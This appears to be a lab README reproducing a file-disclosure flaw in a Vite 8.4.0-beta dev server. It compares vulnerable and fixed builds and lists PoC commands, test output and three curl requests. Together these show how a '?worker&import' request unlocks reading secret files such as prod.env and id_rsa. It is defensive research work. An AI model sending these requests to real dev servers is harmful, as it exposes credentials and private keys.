# CVE-2026-140098 / GHSA-qppr-rxr4-jjq2 — Vite dev server reads files outside `server.fs.allow`

Two unauthenticated GET requests make a Vite 8.4.0-beta.1 dev server return the
contents of any readable file outside its `server.fs.allow` roots, and not
matched by `server.fs.deny`. Fixed in 8.4.0-beta.2. Published by the Vite team;
not found here. The analysis is in
[`report/CVE-2026-140098.md`](report/CVE-2026-140098.md).

**Beta only.** The advisory's own banner says this affects beta versions;
stable 8.3.x and earlier have no `safeModulePaths` at all. This lab builds both
affected and fixed betas from one Dockerfile, so the differential is real: same
base image, same application, same config, only `VITE_VERSION` differs.

## What the lab shows

```bash
docker run -itd -p 127.0.0.1:5191:5173 --name vitevuln  topsec/vite:8.4.0-beta.1
docker run -itd -p 127.0.0.1:5192:5173 --name vitefixed topsec/vite:8.4.0-beta.2

python3 poc/poc.py --target http://127.0.0.1:5191 --expect beta.1   # exit 0
python3 poc/poc.py --target http://127.0.0.1:5192 --expect beta.2   # exit 0
```

`poc/` uses only the standard library and needs no access to the container.

```
beta.1 (vulnerable)
  request                                   observed                 expected                 verdict
  ---------------------------------------------------------------------------------------------------
  control   GET / (dev server alive)        HTTP 200 +/@vite/client  HTTP 200 +/@vite/client  OK
  control   GET /@fs/<file> (before)        HTTP 403 Restricted      HTTP 403 Restricted      OK
  control   GET ?worker&import (trigger)    HTTP 200 wrapper+path    HTTP 200 wrapper+path    OK
  exploit   GET /@fs/<file> (after)         HTTP 200 DISCLOSED       HTTP 200 file content    OK
  control   GET /@fs/app/main.js (in-root)  HTTP 200                 HTTP 200                 OK
  control   GET /@fs/.env (deny-listed)     HTTP 403 Registered      HTTP 403 (deny wins)     OK
HEADLINE: CONFIRMED -- two unauthenticated GETs made the dev server return a file outside server.fs.allow

beta.2 (fixed)
  control   GET ?worker&import (trigger)    HTTP 200 wrapper+path    HTTP 200 wrapper+path    OK
  fixed     GET /@fs/<file> (after)         HTTP 403 Restricted      HTTP 403 Restricted      OK
```

**The trigger request is answered identically on both builds.** Beta.2 still
returns 200 with a `WorkerWrapper` body; the fix gates the *registration*, not
the endpoint. Only the follow-up read differs. A test that checks "did the
trigger return 200" would call both builds vulnerable — which is why row 4 is
the verdict row and row 3 is a control.

`--expect` picks the required behaviour and the script exits non-zero on
disagreement, in both directions (verified on fresh containers):

| Direction | Exit |
|---|---|
| `--expect beta.1` on beta.1 | 0 |
| `--expect beta.2` on beta.2 | 0 |
| `--expect beta.2` on beta.1 | **1** |
| `--expect beta.1` on beta.2 | **1** |

### Re-running against an already-exploited container

`safeModulePaths` is process state and is never cleared, so once a path has been
registered that dev server instance keeps serving it. The PoC probes its
candidates first and **refuses to run** rather than reporting a meaningless
"row 2 was already 200":

```
ERROR: every candidate path is already served by this dev server. ...
       Re-create the container to observe the 403 -> 200 transition again
```

Re-create the container between runs, or pass `--path/--marker` for a file the
target still denies.

## Images

Two images, `topsec/vite:8.4.0-beta.1` (vulnerable) and `topsec/vite:8.4.0-beta.2`
(fixed). Both are built from one Dockerfile whose only variable is
`--build-arg VITE_VERSION`, on `node:24-alpine`, and both were started and probed
over HTTP before delivery (`verify-image.sh`: HTTP 200, 310 B, title `vite lab`).

Each exports as a 279 MB tar with a round-trip `docker load` check;
`sha256sum` of the two delivered tars:

```
1b30c58c3cdce2f2cf129080741053bef9511997826e9227bc854e8356052f09  topsec-vite-8.4.0-beta.1.tar
e260212a7f41a46fb72af9a08b73a13b1ff4a33ca5bbf21ebc143d1bd757fd3f  topsec-vite-8.4.0-beta.2.tar
```

**The image definition and the tars are not in this directory** — they live with
the lab environment, as with the other entries here. What is reproducible from
this directory is the claim: the PoC, the report and the two pcaps are the files
the analysis was written from.

## Running it

If you have the image:

```bash
docker run -itd -p 127.0.0.1:5191:5173 --name vitevuln topsec/vite:8.4.0-beta.1
docker port vitevuln          # if you used -P instead of a fixed -p
```

If you do not, the PoC also runs against any Vite dev server you start yourself —
`npm i vite@8.4.0-beta.1 && npx vite --host` — provided it exposes a file outside
the project root that is not in `server.fs.deny`, and that you pass
`--path/--marker` for that file:

```bash
python3 poc/poc.py --target http://127.0.0.1:5173 --expect beta.1 \
                   --path /etc/hostname --marker "$(hostname)"
```

| | |
|---|---|
| Port | **5173** in the container (`--port 5173` when using `-P`) |
| Credentials | none — the dev server has no authentication, which is the point |
| Env overrides | `HOST` (default `0.0.0.0`), `PORT` (default `5173`) |
| Project root | `/app` |
| Fixtures outside the allow-list | `/srv/secret/prod.env`, `/srv/secret/id_rsa`, `/srv/secret/.env` |

`-P` picks a new host port on every re-create — always re-read `docker port`.

One-shot check without the PoC:

```bash
# 403: the allow-list applies
curl --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:5191/@fs/srv/secret/prod.env

# 200: register the path
curl --noproxy '*' "http://127.0.0.1:5191/@fs/srv/secret/prod.env?worker&import"

# 200 + file contents on beta.1, still 403 on beta.2
curl --noproxy '*' http://127.0.0.1:5191/@fs/srv/secret/prod.env
```

`--noproxy '*'` is required on this host: there is a global proxy and a
loopback-mapped port gets hijacked by it otherwise.

## What it does NOT show

- **Not a blanket file read.** `server.fs.deny` still applies after
  registration. The lab's `/srv/secret/.env` is deny-listed and stays 403 —
  deliberately, so the claim is not overstated.
- **No code execution.** The disclosed bytes are served as `text/javascript`.
  Turning that into execution needs a browser on the origin or a same-origin
  fetch; not attempted.
- **The fix is not isolated by bisection.** The two releases differ by more than
  the one predicate; the claim that the `server.fs.strict === "extended"` gate
  is the fix is read from the released source, not proven by an experiment.
- **No stable version was built.** Only the two betas. The advisory says stable
  was never affected; that is quoted, not verified here.
- **`?wasm` alone is not a trigger**, contrary to a loose reading of the
  advisory — see the trigger table in the report.

## Layout

```
poc/poc.py                              the reproducer; --expect beta.1|beta.2
captures/CVE-2026-140098-beta.1.pcap    frame 46 = the disclosure
captures/CVE-2026-140098-beta.2.pcap    frame 46 = a 403; everything else identical
captures/captures.sha256                integrity of the two pcaps
report/CVE-2026-140098.md               source diff, line pinning, measured deviations
```

The two `captures/*.txt` transcripts and the `docker/` directory stay with the lab
environment; the report quotes everything from them that matters.

## Warning

The dev server has no authentication and this image is deliberately exposed to
`0.0.0.0` inside the container. Bind published ports to loopback
(`-p 127.0.0.1:…`) as above, and remove the containers when done. Never publish
a Vite dev server to an untrusted network — that exposure is the advisory's own
precondition.
